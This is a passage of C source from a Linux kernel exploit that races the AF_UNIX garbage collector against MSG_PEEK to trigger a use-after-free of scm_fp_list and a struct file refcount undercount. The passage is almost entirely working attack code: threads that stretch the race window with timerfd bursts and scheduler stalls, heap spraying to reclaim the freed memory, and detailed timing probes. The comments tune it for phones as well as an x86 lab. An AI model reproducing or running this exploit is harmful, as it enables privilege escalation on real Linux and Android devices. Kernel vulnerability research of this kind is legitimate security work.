               timespec_diff_ns(&t_first, &start_time),
               timespec_diff_ns(&t_spray_end, &start_time),
               ctx->gc_delay, ctx->peek_close_ns);
        fflush(stdout);
    }

    //@race_window(name="scm_fp_dup vs unix_destruct_scm", end="send_fds(reclaim)", after="kfree(scm_fp_list)")

    return NULL;
}

static volatile int  g_probe_fd = -1;
static volatile int  g_probe_go;
static volatile int  g_probe_done;
static volatile long g_probe_zero_rel;
static struct timespec g_probe_start;

/* Wakes on CPU1 while the peek thread is inside scm_fp_dup() and then
 * spins in userspace, so the get_file() loop stops across the GC free.
 * A freshly woken task preempts the running one (CONFIG_PREEMPT), even
 * without privileges, because its vruntime is far behind. */
static int  g_stall_tfd = -1;
static struct timespec g_dbg_peek_time;
static volatile int g_stall_go;

static int  g_burst_n;          /* timerfds in the stall burst (0 = off) */
static long g_burst_at_ns;      /* burst fires at start_time + this */
static long g_burst_at_start;
static long g_burst_at_step;
static long g_burst_at_max;
static int  g_burst_rel;       /* burst_at relative to peek_time */
static int  g_burst_search;    /* two-sided search on g_burst_at_ns */
static int  g_burst_at_fix;    /* pin the burst offset, do not search */
static int  g_alias_early;     /* probe the alias right after Step 7 */
static int  g_file_spam;       /* lab: N threads churning eventfd() on the
                                * chain CPU, stealing freed filp slots */
static volatile int g_file_spam_stop;
static int *g_burst_fds;
static int  g_burst_alloc_n;
/* Pre-allocate this many of the spray socket skbs *before* Step 7 frees the
 * UAF pipe, so the only order-2 allocation between that free and Step 9 is
 * the one that must land on pipe->bufs.  It also keeps the freed struct file
 * alive for fewer syscalls: on a busy phone any task allocating a file on
 * our CPU can take the freed filp out of the per-CPU freelist. */
static int  g_pre_skbs;

static inline long now_ns_unx(void) {
    struct timespec t; clock_gettime(CLOCK_MONOTONIC, &t);
    return (long)t.tv_sec * 1000000000L + t.tv_nsec;
}

/* Move the burst offset one step inside the configured sweep range.  The
 * step and range default to the x86 lab's 4-6.25 us window; a device with a
 * much longer path (the phone needs ~64 us, because the 60000-timer storm is
 * armed relative to peek_time and the recv thread is descheduled by the
 * previous storm) sets UNX_BURST_AT_START/STEP/MAX and the sweep follows
 * that range instead of jumping back to 4000 ns.  A pinned offset
 * (UNX_BURST_AT_FIX) is never moved: without an "early" sample the parent
 * cannot tell "freeze before the loop" from "freeze after it". */
static void burst_nudge(void) {
    long step, lo, hi;

    if (g_burst_at_fix)
        return;
    step = g_burst_at_step ? g_burst_at_step : 500;
    lo   = g_burst_at_start ? g_burst_at_start : 4000;
    hi   = g_burst_at_max ? g_burst_at_max : 6250;
    if (hi < lo)
        hi = lo;
    g_burst_at_ns += step;
    if (g_burst_at_ns > hi)
        g_burst_at_ns = lo;
}

/* A burst of timerfds expiring together is processed by a single long
 * hrtimer interrupt, freezing the CPU (and so the recv thread) for
 * ~0.08us per timer.  All armed at an absolute instant. */
static void arm_burst(int n, struct timespec *at)
{
    if (!g_burst_fds) {
        g_burst_fds = (int *)calloc(n, sizeof(int));
        if (!g_burst_fds)
            return;
        g_burst_alloc_n = n;
    }
    struct itimerspec its = {0};
    its.it_value = *at;
    int ok = 0, failed = 0;
    long t0 = now_ns_unx();
    for (int i = 0; i < n; i++) {
        if (g_burst_fds[i] <= 0) {
            g_burst_fds[i] = timerfd_create(CLOCK_MONOTONIC, TFD_NONBLOCK);
            if (g_burst_fds[i] < 0) { g_burst_fds[i] = 0; failed++; continue; }
        }
        if (timerfd_settime(g_burst_fds[i], TFD_TIMER_ABSTIME, &its, NULL) == 0)
            ok++;
        else
            failed++;
    }
    long at_ns = (long)at->tv_sec * 1000000000L + at->tv_nsec;
    printf("[BURST] n=%d ok=%d failed=%d at_ns=%ld arm_ms=%ld\n",
           n, ok, failed, at_ns, (now_ns_unx() - t0) / 1000000L);
    fflush(stdout);
}

/* The burst is only needed across the peek.  Its timerfds are ~60k file
 * objects; keeping them for the chain costs memory the order-2 stages
 * need, and a parked child would hold them for the rest of the boot. */
static void close_burst_fds(void)
{
    if (!g_burst_fds)
        return;
    int cnt = g_burst_alloc_n ? g_burst_alloc_n : g_burst_n;
    for (int i = 0; i < cnt; i++) {
        if (g_burst_fds[i] > 0) {
            close(g_burst_fds[i]);
            g_burst_fds[i] = 0;
        }
    }
}

static inline long ts_to_ns(const struct timespec *t) {
    return (long)t->tv_sec * 1000000000L + t->tv_nsec;
}

static int futex_wait_word(volatile int *uaddr, int val) {
    return (int)syscall(SYS_futex, (int *)uaddr, FUTEX_WAIT_PRIVATE, val,
                        NULL, NULL, 0);
}

static int futex_wake_word(volatile int *uaddr, int n) {
    return (int)syscall(SYS_futex, (int *)uaddr, FUTEX_WAKE_PRIVATE, n,
                        NULL, NULL, 0);
}

/* Demote only the calling thread.  SCHED_IDLE would be wrong here: the
 * scheduler's sched_idle_cpu() then advertises this CPU as "idle" and
 * pulls the unbound GC worker onto it (starving us even more).  A high
 * nice value still loses every wakeup preemption to the nice-0 stall
 * thread, but is not attractive to the load balancer. */
static void set_sched_idle(void) {
    setpriority(PRIO_PROCESS, (id_t)syscall(SYS_gettid), 19);
}

/* Runs on the recv CPU.  Blocks in futex_wait; when woken it preempts the
 * SCHED_IDLE peek thread and burns g_pstall_dur_ns in userspace, keeping the
 * CPU away from the peek thread for the whole GC free + reclaim. */
static void* pstall_thread(void *arg) {
    (void)arg;
    pin_cpu(g_recv_cpu);
    while (g_pstall_word == 0)
        futex_wait_word(&g_pstall_word, 0);

    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    long peek_abs = ts_to_ns(&g_dbg_peek_time);
    long start_abs = ts_to_ns(&t0);
    long end_ns = start_abs + g_pstall_dur_ns;
    while (ts_to_ns(&t0) < end_ns) {
        for (int i = 0; i < 64; i++)
            CPU_RELAX();
        clock_gettime(CLOCK_MONOTONIC, &t0);
    }
    clock_gettime(CLOCK_MONOTONIC, &t1);
    printf("[PS] cpu=%d start=%ld end=%ld dur=%ld\n", sched_getcpu(),
           start_abs - peek_abs, ts_to_ns(&t1) - peek_abs,
           ts_to_ns(&t1) - start_abs);
    fflush(stdout);
    g_pstall_done = 1;
    return NULL;
}

/* Runs on a third CPU, which stays busy so the unbound GC worker is not
 * placed there.  Spins to an absolute deadline and wakes the stall thread. */
static void* pstall_waker(void *arg) {
    (void)arg;
    pin_cpu(g_wake_cpu);
    while (!g_pstall_armed)
        CPU_RELAX();
    while (now_ns_unx() < g_pstall_deadline_ns)
        CPU_RELAX();
    g_pstall_word = 1;
    futex_wake_word(&g_pstall_word, 1);
    /* Stay runnable until the stall is over: keeps this CPU non-idle. */
    long lim = g_pstall_deadline_ns + g_pstall_dur_ns + 20000000L;
    while (!g_pstall_done && now_ns_unx() < lim)
        CPU_RELAX();
    return NULL;
}

static void start_pstall(void) {
    g_pstall_word = 0;
    g_pstall_done = 0;
    g_pstall_armed = 0;
    pthread_t w, s;
    if (pthread_create(&w, NULL, pstall_waker, NULL) != 0)
        return;
    pthread_detach(w);
    if (pthread_create(&s, NULL, pstall_thread, NULL) != 0)
        return;
    pthread_detach(s);
    if (g_recv_idle)
        set_sched_idle();
    g_pstall_armed = 1;
}

static void* stall_thread(void *arg)
{
    (void)arg;
    pin_cpu(g_recv_cpu);
    while (!g_stall_go)
        CPU_RELAX();
    uint64_t expirations;
    if (read(g_stall_tfd, &expirations, sizeof(expirations)) < 0) {
        printf("[ST] read err %d\n", errno); fflush(stdout);
        return NULL;
    }
    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    int sent = 0, can_send = (g_stall_send && g_stall_sv[1] >= 0);
    long next_send = 0, el = 0;
    do {
        clock_gettime(CLOCK_MONOTONIC, &t1);
        el = timespec_diff_ns(&t1, &t0);
        if (can_send && sent < g_stall_send_max && el >= next_send) {
            if (send_fds(g_stall_sv[1], g_stall_fds, SPRAY_MAX_FDS) >= 0)
                sent++;
            else
                can_send = 0;   /* queue full: keep spinning */
            next_send = el + g_stall_send_gap_ns;
        }
    } while (el < g_stall_ns);
    g_stall_sent = sent;
    printf("[ST] cpu=%d t0=%ld t1=%ld ns=%ld exp=%llu sent=%d\n", sched_getcpu(),
           timespec_diff_ns(&t0, &g_dbg_peek_time),
           timespec_diff_ns(&t1, &g_dbg_peek_time),
           timespec_diff_ns(&t1, &t0), (unsigned long long)expirations, sent);
    fflush(stdout);
    return NULL;
}

static void* probe_thread(void *arg)
{
    (void)arg;
    pin_cpu(0);
    while (!g_probe_go)
        ;
    for (;;) {
        int q = -1;
        struct timespec tn;
        ioctl(g_probe_fd, FIONREAD, &q);
        clock_gettime(CLOCK_MONOTONIC, &tn);
        if (q == 0) {
            g_probe_zero_rel = timespec_diff_ns(&tn, &g_probe_start);
            break;
        }
        if (timespec_diff_ns(&tn, &g_probe_start) > 30000000L)
            break;
    }
    g_probe_done = 1;
    return NULL;
}

static void *contend_thread(void *arg) {
    (void)arg;
    pin_cpu(g_contend_cpu);
    while (!g_contend_go) {
#if defined(__aarch64__)
        asm volatile("yield" ::: "memory");
#else
        CPU_RELAX();
#endif
    }
    struct timespec end, now;
    clock_gettime(CLOCK_MONOTONIC, &end);
    timespec_add_ns(&end, g_contend_ns);
    do {
        for (int i = 0; i < g_contend_nfds; i++) {
            int d = dup(g_contend_fds[i]);
            if (d >= 0) {
                close(d);
                g_contend_ops++;
            }
        }
        {
            struct timespec cn;
            clock_gettime(CLOCK_MONOTONIC, &cn);
            g_contend_last_ns = (unsigned long long)ts_to_ns(&cn);
        }
        if (g_contend_stop)
            break;
        clock_gettime(CLOCK_MONOTONIC, &now);
    } while (timespec_diff_ns(&end, &now) > 0);
    return NULL;
}

void* race_recv_thread(void *arg) {
    auto *ctx = (exploit_ctx *)arg;
    pin_cpu(g_recv_cpu);

    while (!ctx->start_time_set.load()) {
#if defined(__aarch64__)
        asm volatile("yield" ::: "memory");
#else
        CPU_RELAX();
#endif
    }

    struct timespec start_time = ctx->start_time;

    /* The contention thread has to exist before the peek: creating it in
     * the last few microseconds costs 100s of us on a loaded phone and
     * pushed the MSG_PEEK past the freeze instant. */
    pthread_t contend_handle;
    bool have_contend = false;
    if (g_contend) {
        g_contend_nfds = 0;
        for (int i = 0; i < NUM_SCM_PIPES && i < 256; i++)
            g_contend_fds[g_contend_nfds++] = ctx->scm_pipes[i].write;
        g_contend_stop = 0;
        g_contend_go = 0;
        have_contend = (pthread_create(&contend_handle, NULL, contend_thread,
                                       NULL) == 0);
    }

    if (g_spray_ncpus || g_peek_spray_ncpus) {
        g_spray_t0 = start_time;
        if (g_sched_spray) {
            timespec_add_ns(&g_spray_t0,
                            ctx->gc_delay + ctx->peek_close_ns + g_sched_at_ns);
        } else {
            /* Anchor at the MSG_PEEK instant, not at gc_delay: the GC frees
             * the peeked fpl during the peek and the storm has to still be
             * allocating at that moment. */
            timespec_add_ns(&g_spray_t0,
                            ctx->gc_delay + ctx->peek_close_ns - g_spray_pre_ns);
        }
        g_spray_go = 1;
    }

    // gc_with_wrong_flag_time = start_time + gc_delay: recv_fd(victim) + close(receiver)
    // peek_time = start_time + gc_delay + msg_peek_close_duration: MSG_PEEK files
    struct timespec gc_with_wrong_flag_time = start_time;
    timespec_add_ns(&gc_with_wrong_flag_time, ctx->gc_delay);

    struct timespec peek_time = gc_with_wrong_flag_time;
    timespec_add_ns(&peek_time, ctx->peek_close_ns);

    /* Burst mode: arm a dense burst at start_time + g_burst_at_ns during the
     * setup lead. The recv thread enters recvmsg() at peek_time (below); the
     * burst must fire just after kmemdup() has copied the live fpl and before
     * the get_file() loop finishes, then last past the GC free + reclaim. */
    if (g_burst_n > 0) {
        struct timespec burst_at = g_burst_rel ? peek_time : start_time;
        timespec_add_ns(&burst_at, g_burst_at_ns);
        arm_burst(g_burst_n, &burst_at);
    }
    struct timespec t_arm_done;
    clock_gettime(CLOCK_MONOTONIC, &t_arm_done);
    g_dbg_peek_time = peek_time;

    // Widens the scm_fp_dup window
    if (g_burst_n == 0)
        setup_timerfd_storm(g_num_recv_timers, &peek_time, ctx->scm_fp_dup_delay);

    if (g_pstall) {
        g_dbg_peek_time = peek_time;
        g_pstall_deadline_ns = ts_to_ns(&peek_time) + g_stall_off_ns;
        start_pstall();
    }

    pthread_t stall_handle;
    bool have_stall = false;
    if (g_stall_ns > 0 && g_stall_send && g_under_eof && g_spray_ncpus > 0 &&
        g_spray_pipe[0][1] >= 0) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_stall_sv) == 0) {
            int big = 8 << 20;
            setsockopt(g_stall_sv[0], SOL_SOCKET, SO_RCVBUF, &big, sizeof(big));
            setsockopt(g_stall_sv[1], SOL_SOCKET, SO_SNDBUF, &big, sizeof(big));
            fcntl(g_stall_sv[1], F_SETFL, O_NONBLOCK);
            for (int i = 0; i < SPRAY_MAX_FDS; i++)
                g_stall_fds[i] = g_spray_pipe[0][1];
        } else {
            g_stall_sv[0] = g_stall_sv[1] = -1;
        }
    }
    if (g_stall_ns > 0) {
        g_stall_tfd = timerfd_create(CLOCK_MONOTONIC, 0);
        if (g_stall_tfd >= 0) {
            g_stall_go = 0;
            pthread_create(&stall_handle, NULL, stall_thread, NULL);
            struct timespec stall_at = peek_time;
            timespec_add_ns(&stall_at, g_stall_off_ns);
            setup_timerfd_abs(g_stall_tfd, &stall_at);
            /* The stall thread was created above, so it still has nice 0;
             * demote ourselves only now so its wakeup preempts us. */
            if (g_recv_nice)
                nice(g_recv_nice);
            g_stall_go = 1;
            have_stall = true;
        }
    }

    wait_abs_time(&start_time);
    struct timespec t_wake;
    clock_gettime(CLOCK_MONOTONIC, &t_wake);

    // Wait for the workqueue to clear the PENDING bit (first __unix_gc starts)
    if (g_recv_trigger_gc)
        busywait_ns(g_kworker_enter_delay_ns);
    struct timespec t_bw;
    clock_gettime(CLOCK_MONOTONIC, &t_bw);

    //@race_window(name="Vulnerability", start="WRITE_ONCE(gc_in_progress, true)", before="WRITE_ONCE(gc_in_progress, false)")

    // Trigger unix GC
    // The gc_in_progress is set to true and the unix_gc kworker is queued
    if (g_recv_trigger_gc)
        trigger_gc();
    struct timespec t_gc;
    clock_gettime(CLOCK_MONOTONIC, &t_gc);

    // Wait for the first GC to release unix_gc_lock
    // After this, the first __unix_gc sets gc_in_progress to false
    // and the second __unix_gc starts with gc_in_progress == false

    // Second GC is running while gc_in_progress is false
    // Wait for the MSG_PEEK+close vs GC window to start
    if (g_recv_spin)
        spin_abs(&gc_with_wrong_flag_time);
    else
        wait_abs_sleep(&gc_with_wrong_flag_time);
    struct timespec t_gcw;
    clock_gettime(CLOCK_MONOTONIC, &t_gcw);

    //@race_window(name="MSG_PEEK+close vs GC", start="get_file(victim)", after="unix_vertex_dead(victim)")

    // victim was checked with only inflight refcounts (GC decides it is dead)
    // victim.f_count += 1
    // Normally the SCC that is checked right now must be deferred using seqcount_t locking
    // but the gc_in_progress flag is set to false which disables the locking
    struct timespec t_recv0, t_recv1, t_close1;
    clock_gettime(CLOCK_MONOTONIC, &t_recv0);
    int victim = recv_fd(ctx->receiver_fd, MSG_PEEK | MSG_DONTWAIT);
    clock_gettime(CLOCK_MONOTONIC, &t_recv1);

    // GC has checked the victim and is now checking the dummy sockets
    // drop f_count of the receiver, so the GC treats it as dead too
    // receiver.f_count -= 1
    int cclose_rc = 0, cclose_err = 0;
    if (!g_no_close) {
        errno = 0;
        cclose_rc = close(ctx->receiver_fd);
        cclose_err = errno;
    }
    clock_gettime(CLOCK_MONOTONIC, &t_close1);
    if (getenv("UNX_RAWDBG")) {
        struct stat st;
        int left = -1;
        if (fstat(ctx->receiver_fd, &st) == 0) left = 0;
        printf("[ALIVE] fstat_after_close=%d\n", left);
    }
    if (getenv("UNX_RAWDBG"))
        printf("[FD] receiver_fd=%d victim_fd=%d rp=%ld close_rc=%d err=%d post=%d\n",
               ctx->receiver_fd, victim, timespec_diff_ns(&t_recv1, &t_recv0),
               cclose_rc, cclose_err, fcntl(ctx->receiver_fd, F_GETFD));
    long recv_pre_ns = timespec_diff_ns(&t_recv1, &t_recv0);
    long close_pre_ns = timespec_diff_ns(&t_close1, &t_recv1);
    long prework_ns = timespec_diff_ns(&t_close1, &t_recv0);

    //@race_window(name="MSG_PEEK+close vs GC", end="fput(receiver)", before="unix_vertex_dead(receiver)")

    pthread_t probe_handle;
    bool have_probe = false;
    if (g_measure_purge) {
        g_probe_fd = victim;
        g_probe_start = start_time;
        g_probe_zero_rel = -1;
        g_probe_done = 0;
        g_probe_go = 1;
        pthread_create(&probe_handle, NULL, probe_thread, NULL);
        have_probe = true;
    }

    /* Evict the victim fds' file structs from this CPU's caches so the
     * get_file() loop in scm_fp_dup() is a long run of misses. */
    if (g_sweep_mb > 0) {
        struct timespec sweep_until = peek_time;
        timespec_sub_ns(&sweep_until, 15000);
        thrash_until(&sweep_until);
    }

    /* Start the f_count contention helper shortly before the peek so its
     * dup()/close() churn is already bouncing the struct file cachelines
     * when scm_fp_dup() walks them. */
    if (have_contend) {
        struct timespec contend_at = peek_time;
        timespec_sub_ns(&contend_at, g_contend_pre_ns);
        wait_abs_time(&contend_at);
        g_contend_go = 1;
    }

    wait_abs_time(&peek_time);

    //@race_window(name="scm_fp_dup vs unix_destruct_scm", start="scm_fp_dup(scm_fp_list)", before="unix_detach_fds(pipes_skb)")

    // scm_fp_dup() works with a freed scm_fp_list which we are reclaiming in the GC thread
    // we assume that the scm_fp_dup() will stall under the timerfd storm
    // and will call get_file() on other files from the sprayed scm_fp_list
    struct timespec t_peek_start, t_peek_end;
    clock_gettime(CLOCK_MONOTONIC, &t_peek_start);
    int peeked_fds[SCM_MAX_FD];
    int peek_count = recv_fds_len(victim, MSG_PEEK | MSG_DONTWAIT, peeked_fds,
                                  SCM_MAX_FD, g_peek_data);
    clock_gettime(CLOCK_MONOTONIC, &t_peek_end);
    long peek_ns = timespec_diff_ns(&t_peek_end, &t_peek_start);
    long late_ns = timespec_diff_ns(&t_peek_start, &peek_time);
    if (have_contend) {
        g_contend_stop = 1;
        pthread_join(contend_handle, NULL);
    }
    if (have_stall)
        pthread_join(stall_handle, NULL);

    if (have_probe) {
        pthread_join(probe_handle, NULL);
        printf("[PURGE] zero=%ld late=%ld peek_ns=%ld n=%d gc=%ld pc=%ld\n",
               g_probe_zero_rel, late_ns, peek_ns, peek_count,
               ctx->gc_delay, ctx->peek_close_ns);
        fflush(stdout);
        _exit(1);
    }

    // Wait for the second GC to release unix_gc_lock
    // that means it already spliced receive queues
    // and we can check if the GC purged it
    sync_unix_gc_lock();

    struct timespec t_sync;
    clock_gettime(CLOCK_MONOTONIC, &t_sync);
    long sync_at = timespec_diff_ns(&t_sync, &peek_time);

    /* Read the lab kernel's GC/UAF timestamps *before* the 1-byte queue
     * check below, which would otherwise issue its own MSG_PEEK and
     * overwrite the dup event we care about. */
    uint64_t gc_collect_abs = 0, gc_unlock_abs = 0, gc_walk_abs = 0, gc_purge_abs = 0;
    uint64_t dup_enter_abs = 0, dup_ls_abs = 0, dup_le_abs = 0, free_abs = 0;
    unsigned gseq = 0, gskbs = 0, gncol = 0, dup_cnt = 0, free_cnt = 0;
    unsigned dup_iters = 0;
    unsigned gruns = 0, gskips = 0;
    unsigned gc_cpu = 0, free_cpu = 0;
    unsigned long dup_ptr = 0, free_ptr = 0;
    unsigned long long gcfree_ns = 0, w0 = 0, w1 = 0, d0 = 0, d1 = 0;
    unsigned long long samefree_ns = 0;
    unsigned long samefree_ptr = 0;
    unsigned samefree_cnt = 0, samefree_cpu = 0, samefree_hits = 0;
    unsigned long long vchk_ns = 0, rchk_ns = 0;
    unsigned vchk_idx = 0, rchk_idx = 0, vchk_qlen = 0;
    unsigned wcpu = 0, w1cpu = 0;
    unsigned long long live_ns = 0;
    unsigned live_idx = 0, live_ref = 0, live_deg = 0, graph_idx = 0;
    unsigned v251_idx = 0, v251_qlen = 0;
    unsigned long long v251_ns = 0;
    unsigned dn = 0;
    unsigned long gcfree_ptr = 0;
    unsigned gcfree_cnt = 0, gcfree_cpu = 0;
    unsigned rc_hits = 0;
    unsigned long long rc_ns = 0;
    usleep(2000);
    {
        FILE *uf = fopen("/proc/unxdbg", "r");
        if (uf && getenv("UNX_RAWDBG")) {
            char line[1024];
            while (fgets(line, sizeof(line), uf)) fputs(line, stdout);
            fflush(stdout);
            rewind(uf);
        }
        if (uf) {
            unsigned long long a = 0, b = 0, c = 0, d = 0, e = 0, f = 0, g = 0, h = 0;
            if (fscanf(uf, "%llu %llu %llu %llu %u %u %u %llu %llu %llu %u %u %lx %llu %u %lx %u %u %u %u %llu %u %lx %u %llu %llu %llu %llu %u %llu %lx %u %u %u %llu %u %llu %u %u %llu %u %u %u %u %u %u %u %llu %u %u %llu",
                       &a, &b, &c, &d, &gseq, &gskbs, &gncol,
                       &e, &f, &g, &dup_cnt, &dup_iters, &dup_ptr, &h, &free_cnt, &free_ptr,
                       &gruns, &gskips, &gc_cpu, &free_cpu,
                       &gcfree_ns, &gcfree_cnt, &gcfree_ptr, &gcfree_cpu,
                       &w0, &w1, &d0, &d1, &dn,
                       &samefree_ns, &samefree_ptr, &samefree_cnt, &samefree_cpu,
                       &samefree_hits,
                       &vchk_ns, &vchk_idx, &rchk_ns, &rchk_idx,
                       &vchk_qlen,
                       &live_ns, &live_idx, &live_ref, &live_deg, &graph_idx,
                       &wcpu, &w1cpu, &v251_idx, &v251_ns, &v251_qlen,
                       &rc_hits, &rc_ns) == 51) {
                if (getenv("UNX_RAWDBG")) { printf("[PARSE] ok\n"); fflush(stdout); }
                gc_collect_abs = a;
                gc_unlock_abs = b;
                gc_walk_abs = c;
                gc_purge_abs = d;
                dup_enter_abs = e;
                dup_ls_abs = f;
                dup_le_abs = g;
                free_abs = h;
            }
            fclose(uf);
        }
    }
    /* The second MSG_PEEK re-runs scm_fp_dup() on the same (possibly
     * freed) scm_fp_list.  It is only worth that risk when the first peek
     * installed our full list: a shorter one already proved that kmemdup()
     * copied a reclaimed fpl, so the attempt will be retried whatever the
     * queue state is.  */
    bool purged;
    if (peek_count == NUM_SCM_PIPES && g_qcheck)
        purged = check_receive_queue_is_purged(victim);
    else
        purged = true;
    long peek_start_abs = (long)((uint64_t)t_peek_start.tv_sec * 1000000000ULL +
                                 (uint64_t)t_peek_start.tv_nsec);
    long peek_end_abs = (long)((uint64_t)t_peek_end.tv_sec * 1000000000ULL +
                               (uint64_t)t_peek_end.tv_nsec);
#define RELGC(x) ((x) ? (long)((x) - (uint64_t)peek_start_abs) : 0)
    long cs = RELGC(gc_collect_abs);
    long us = RELGC(gc_unlock_abs);
    long ws = RELGC(gc_walk_abs);
    long ps = RELGC(gc_purge_abs);
    long den = RELGC(dup_enter_abs);
    long ds = RELGC(dup_ls_abs);
    long de = RELGC(dup_le_abs);
    long fr = RELGC(free_abs);
    long gfr = gcfree_ns ? (long)(gcfree_ns - (uint64_t)peek_start_abs) : 0;
    long gw0 = w0 ? (long)(w0 - (uint64_t)peek_start_abs) : 0;
    long gw1 = w1 ? (long)(w1 - (uint64_t)peek_start_abs) : 0;
    long gd0 = d0 ? (long)(d0 - (uint64_t)peek_start_abs) : 0;
    long gd1 = d1 ? (long)(d1 - (uint64_t)peek_start_abs) : 0;
    int same_fpl = (dup_ptr && dup_ptr == free_ptr);
    printf("[T] n=%d sync=%ld purged=%d gc=%ld pc=%ld late=%ld pns=%ld den=%ld cs=%ld us=%ld ws=%ld ps=%ld ds=%ld de=%ld fr=%ld dc=%u di=%u fc=%u dptr=%lx fptr=%lx same=%d runs=%u skips=%u gccpu=%u fcpu=%u gfr=%ld gfc=%u gfptr=%lx gfcpu=%u rp=%ld cp=%ld arm=%ld wk=%ld bw=%ld gt=%ld gw=%ld\n",
           peek_count, sync_at, (int)purged, ctx->gc_delay,
           ctx->peek_close_ns, late_ns, peek_ns,
           den, cs, us, ws, ps, ds, de, fr, dup_cnt, dup_iters, free_cnt, dup_ptr, free_ptr, same_fpl,
           gruns, gskips, gc_cpu, free_cpu, gfr, gcfree_cnt, gcfree_ptr, gcfree_cpu,
           recv_pre_ns, close_pre_ns,
           timespec_diff_ns(&t_arm_done, &start_time),
           timespec_diff_ns(&t_wake, &start_time),
           timespec_diff_ns(&t_bw, &start_time),
           timespec_diff_ns(&t_gc, &start_time),
           timespec_diff_ns(&t_gcw, &start_time));
    long sf = samefree_ns ? (long)(samefree_ns - (uint64_t)peek_start_abs) : 0;
    if (getenv("UNX_RAWDBG"))
        printf("[RAW] peekabs=%ld de=%llu ls=%llu le=%llu frn=%llu dc=%u di=%u\n",
               peek_start_abs, (unsigned long long)dup_enter_abs,
               (unsigned long long)dup_ls_abs, (unsigned long long)dup_le_abs,
               (unsigned long long)free_abs, dup_cnt, dup_iters);
    long lns = live_ns ? (long)(live_ns - (uint64_t)peek_start_abs) : 0;
    long vns = vchk_ns ? (long)(vchk_ns - (uint64_t)peek_start_abs) : 0;
    long rns = rchk_ns ? (long)(rchk_ns - (uint64_t)peek_start_abs) : 0;
    printf("[W] w0=%ld w1=%ld d0=%ld d1=%ld dn=%u sf=%ld sfc=%u sfh=%u sfp=%lx samef=%d vi=%u vns=%ld vq=%u ri=%u rns=%ld li=%u lns=%ld lref=%u ldeg=%u gi=%u\n",
           gw0, gw1, gd0, gd1, dn, sf, samefree_cnt, samefree_hits,
           samefree_ptr, (samefree_ptr && samefree_ptr == dup_ptr),
           vchk_idx, vns, vchk_qlen, rchk_idx, rns,
           live_idx, lns, live_ref, live_deg, graph_idx);
    {
        long start_abs = (long)((uint64_t)start_time.tv_sec * 1000000000ULL +
                                (uint64_t)start_time.tv_nsec);
#define RELS(x) ((x) ? (long)((x) - (uint64_t)start_abs) : 0)
        printf("[GS] recv0=%ld recv1=%ld close1=%ld w0=%ld w1=%ld d0=%ld d1=%ld dn=%u vchk1=%ld vi=%u vq=%u rchk1=%ld ri=%u live1=%ld li=%u lref=%u ldeg=%u gi=%u runs=%u skips=%u wcpu=%u w1cpu=%u\n",
               (long)((uint64_t)t_recv0.tv_sec*1000000000ULL + t_recv0.tv_nsec - start_abs),
               (long)((uint64_t)t_recv1.tv_sec*1000000000ULL + t_recv1.tv_nsec - start_abs),
               (long)((uint64_t)t_close1.tv_sec*1000000000ULL + t_close1.tv_nsec - start_abs),
               RELS(w0), RELS(w1), RELS(d0), RELS(d1), dn,
               RELS(vchk_ns), vchk_idx, vchk_qlen, RELS(rchk_ns), rchk_idx,
               RELS(live_ns), live_idx, live_ref, live_deg, graph_idx,
               gruns, gskips, wcpu, w1cpu);
    }
    if (v251_ns) {
        long v = (long)(v251_ns - (uint64_t)peek_start_abs);
        printf("[V251] idx=%u qlen=%u rel=%ld gc=%ld pc=%ld\n",
               v251_idx, v251_qlen, v, ctx->gc_delay, ctx->peek_close_ns);
        fflush(stdout);
    }
    if (rc_hits)
        printf("[RC] hits=%u rel=%ld\n", rc_hits,
               (long)(rc_ns - (uint64_t)peek_start_abs));
    if (g_sweep_mb > 0)
        printf("[SW] passes=%ld mb=%ld\n", g_sweep_passes, g_sweep_mb);
    if (g_contend)
        printf("[CT] ops=%ld last=%lld\n", g_contend_ops,
               (long long)((long long)g_contend_last_ns - (long long)peek_start_abs));
    printf("[TG] sock=%ld close=%ld\n", g_tg_sock_ns, g_tg_close_ns);
    /* The readlink() probes are unsafe once the undercount fires: closing our
     * own pipe fd drops f_count to 0 while the alias fd still points at the
     * file, and __fget_files_rcu() then spins forever on that fd (RCU stall).
     * They are diagnostics only; the real chain below never looks the alias
     * up until after it has taken its own reference. */
    int hit_fifo = 0;
    if (purged && peek_count > 0) {
        int fifo = 0, evfd = 0, other = 0;
        for (int i = 0; i < peek_count; i++) {
            char lnk[64] = {0};
            char path[64];
            snprintf(path, sizeof(path), "/proc/self/fd/%d", peeked_fds[i]);
            ssize_t n = readlink(path, lnk, sizeof(lnk) - 1);
            if (n <= 0) { other++; continue; }
            lnk[n] = 0;
            if (!strncmp(lnk, "pipe:", 5)) fifo++;
            else if (!strncmp(lnk, "anon_inode:[eventfd]", 20)) evfd++;
            else other++;
        }
        hit_fifo = fifo;
        printf("[HIT] n=%d fifo=%d evfd=%d other=%d free_in_loop=%d gc=%ld\n",
               peek_count, fifo, evfd, other,
               (sync_at < late_ns + peek_ns) ? 1 : 0, ctx->gc_delay);
    }

    /* Undercount detector, non-destructive: a peeked write-end pipe alias
     * normally shares the file with its original fd, so f_count == 2.  If
     * get_file() ran on another (sprayed) file because the GC freed the fpl
     * mid-loop, the alias's file has f_count == 1 for two fds. */
    if (g_undercount_probe && purged && peek_count > 0) {
        int fifo = 0, c1 = 0, c2 = 0, cother = 0, first1 = -1;
        for (int i = 0; i < peek_count; i++) {
            char lnk[64] = {0}, path[64];
            snprintf(path, sizeof(path), "/proc/self/fd/%d", peeked_fds[i]);
            ssize_t r = readlink(path, lnk, sizeof(lnk) - 1);
            if (r <= 0 || strncmp(lnk, "pipe:", 5))
                continue;
            fifo++;
            int c = fd_count_probe(peeked_fds[i]);
            if (c >= 0) g_under_c1_known = 1;
            if (c == 1) { c1++; if (first1 < 0) first1 = i; }
            else if (c == 2) c2++;
            else cother++;
        }
        g_under_fifo = fifo;
        g_under_c1 = c1;
        g_under_n = peek_count;
        printf("[UNDER] fifo=%d c1=%d c2=%d cother=%d first1=%d of %d gc=%ld pc=%ld late=%ld pns=%ld\n",
               fifo, c1, c2, cother, first1, peek_count, ctx->gc_delay,
               ctx->peek_close_ns, late_ns, peek_ns);
        fflush(stdout);
    }

    fflush(stdout);
    if (!purged)
        exit(g_under_eof ? 5 : 1);

    // @sleep(desc="wait for all the skbs to be freed")
    usleep(GC_PURGING_TIME);

    /* Turn the peek into a definite verdict before the chain frees
     * anything: a reference leaked onto the spray pipe means the
     * get_file() loop really ran on the sprayed fpl. */
    if (g_under_eof && purged)
